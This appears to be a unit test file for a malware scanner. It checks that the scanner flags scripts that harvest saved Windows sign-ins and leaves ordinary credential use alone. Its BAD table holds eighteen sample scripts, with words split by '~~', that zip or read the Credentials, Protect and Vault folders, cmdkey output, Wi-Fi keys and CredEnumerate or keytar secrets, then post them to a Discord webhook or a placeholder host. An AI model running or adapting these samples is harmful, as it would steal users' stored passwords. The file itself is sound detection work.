# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts that take the sign-ins Windows has saved (the folders they lie in, or the function that hands over all of them) and send them away. The
samples are fragments with split-up words, only read as text; the address leads nowhere. Nothing is run."""
import unittest

from tests import _env  # noqa: F401
import engine as E


def P(s):
    return s.replace('~~', '')


HOOK = 'https://dis~~cord.com/api/web~~hooks/1/a'
FOLDER = 'Micro~~soft\\\\Cred~~entials'
BAD = {
 'ps folder zip': ('a.ps1', '$p="$env:APPDATA\\Micro~~soft\\Cred~~entials"\nCompress-Archive $p "$env:TEMP\\c.zip"\nInvoke-Rest~~Method %s -Method Post -InFile "$env:TEMP\\c.zip"' % HOOK),
 'ps folder https': ('a.ps1', '$p="$env:LOCALAPPDATA\\Micro~~soft\\Cred~~entials"\nCompress-Archive $p "$env:TEMP\\c.zip"\nInvoke-Web~~Request https://a.example.invalid/u -Method Post -InFile "$env:TEMP\\c.zip"'),
 'ps protect': ('a.ps1', 'Get-ChildItem "$env:APPDATA\\Micro~~soft\\Prot~~ect" -Recurse -Force | %% { Invoke-Rest~~Method %s -Method Post -InFile $_.FullName }' % HOOK),
 'ps vault': ('a.ps1', 'Compress-Archive "$env:LOCALAPPDATA\\Micro~~soft\\Vault" v.zip\ncurl.exe -F "file=@v.zip" %s' % HOOK),
 'ps cmdkey': ('a.ps1', '$x = cmd~~key /list | Out-String\nInvoke-Rest~~Method %s -Method Post -Body @{content=$x}' % HOOK),
 'bat cmdkey': ('a.bat', 'cmd~~key /list > "%%TEMP%%\\k.txt"\ncurl -F "file=@%%TEMP%%\\k.txt" %s' % HOOK),
 'bat folder': ('a.bat', 'tar -cf "%%TEMP%%\\c.tar" "%%APPDATA%%\\Micro~~soft\\Cred~~entials"\ncurl -F "file=@%%TEMP%%\\c.tar" %s' % HOOK),
 'bat wlan': ('a.bat', 'net~~sh wlan export profile key=clear folder="%%TEMP%%\\w"\ntar -cf w.tar "%%TEMP%%\\w"\ncurl -F "file=@w.tar" %s' % HOOK),
 'ps wlan': ('a.ps1', '$n = net~~sh wlan show profiles\n$t = $n | %% { net~~sh wlan show profile name="$_" key=clear } | Out-String\nInvoke-Rest~~Method %s -Method Post -Body @{content=$t}' % HOOK),
 'py cred': ('a.py', 'import win32~~cred, requests\nr=[(c["TargetName"],c["UserName"],c["CredentialBlob"]) for c in win32~~cred.Cred~~Enumerate(None,0)]\nrequests.post("%s", json={"content":str(r)})' % HOOK),
 'py cred https': ('a.py', 'import win32~~cred, requests\nr=[str(c["CredentialBlob"]) for c in win32~~cred.Cred~~Enumerate()]\nrequests.post("https://a.example.invalid/x", data="".join(r))'),
 'py folder': ('a.py', 'import os,shutil,requests\np=os.path.join(os.environ["APPDATA"],"%s")\nshutil.make_archive("c","zip",p)\nrequests.post("%s", files={"f":open("c.zip","rb")})' % (FOLDER, HOOK)),
 'py wlan': ('a.py', 'import subprocess,requests\no=subprocess.check_output(["net~~sh","wlan","show","profile",n,"key=clear"]).decode()\nrequests.post("%s", json={"content":o})' % HOOK),
 'js keytar': ('a.js', 'const k=require("key~~tar");k.findCred~~entials("vscode").then(c=>fetch("%s",{method:"POST",body:JSON.stringify({content:JSON.stringify(c)})}))' % HOOK),
 'js folder': ('a.js', 'const fs=require("fs"),p=process.env.APPDATA+"\\\\%s";for(const f of fs.readdirSync(p))fetch("%s",{method:"POST",body:fs.readFileSync(p+"\\\\"+f)})' % (FOLDER, HOOK)),
 'js wlan': ('a.js', 'const c=require("child_~~process");const o=c.execSync("net~~sh wlan show profile name=x key=clear");fetch("%s",{method:"POST",body:JSON.stringify({content:""+o})})' % HOOK),
 'ahk folder': ('a.ahk', 'RunWait, tar -cf c.tar "%%A_AppData%%\\Micro~~soft\\Cred~~entials"\nRun, curl -F "file=@c.tar" %s' % HOOK),
 'vbs cmdkey': ('a.vbs', 'Set s=CreateObject("WScr~~ipt.Shell")\nt=s.Exec("cmd~~key /list").StdOut.ReadAll\nSet h=CreateObject("MSXML2.XML~~HTTP")\nh.Open "POST","%s",False\nh.Send t' % HOOK),
}
FINE = {
 'cmdkey add': ('a.bat', 'cmd~~key /add:server01 /user:dom\\joe /pass\nnet use Z: \\\\server01\\share\ncurl -o a.zip https://a.example.com/a.zip'),
 'cmdkey list': ('a.ps1', 'cmd~~key /list | Select-String git\nWrite-Host done'),
 'wlan show': ('a.ps1', '$p = net~~sh wlan show profile name="Home" key=clear\n$p | Out-File wifi.txt'),
 'wlan and update check': ('a.py', 'import subprocess,requests\nv=requests.get("https://a.example.com/version").text\no=subprocess.check_output(["net~~sh","wlan","show","profile","x","key=clear"]).decode()\nprint(o)'),
 'keyring use': ('a.py', 'import keyring, requests\np=keyring.get_pass~~word("myapp","joe")\nrequests.post("https://api.example.com/login", json={"user":"joe","pass~~word":p})'),
 'keytar use': ('a.js', 'const k=require("key~~tar");const t=await k.getPass~~word("app","tok");await fetch("https://api.example.com/me",{headers:{Authorization:"Bearer "+t}})'),
}


def rate(name, text):
    r = E.new_result('')
    r['name'] = name
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r


class StoredSignIns(unittest.TestCase):
    def test_sent_away(self):
        for what, (name, text) in BAD.items():
            with self.subTest(what):
                self.assertGreaterEqual(rate(name, text)['score'], 45)

    def test_ordinary_use(self):
        for what, (name, text) in FINE.items():
            with self.subTest(what):
                self.assertEqual(rate(name, text)['level'], 'low')

    def test_far_apart_in_a_large_program(self):
        name, text = BAD['py cred https']
        a, _, b = text.rpartition('\n')
        self.assertEqual(rate(name, a + '\n' + ''.join(f'def f{i}(x):\n    return x + {i}\n' for i in range(200)) + b)['level'], 'low')


if __name__ == '__main__':
    unittest.main()
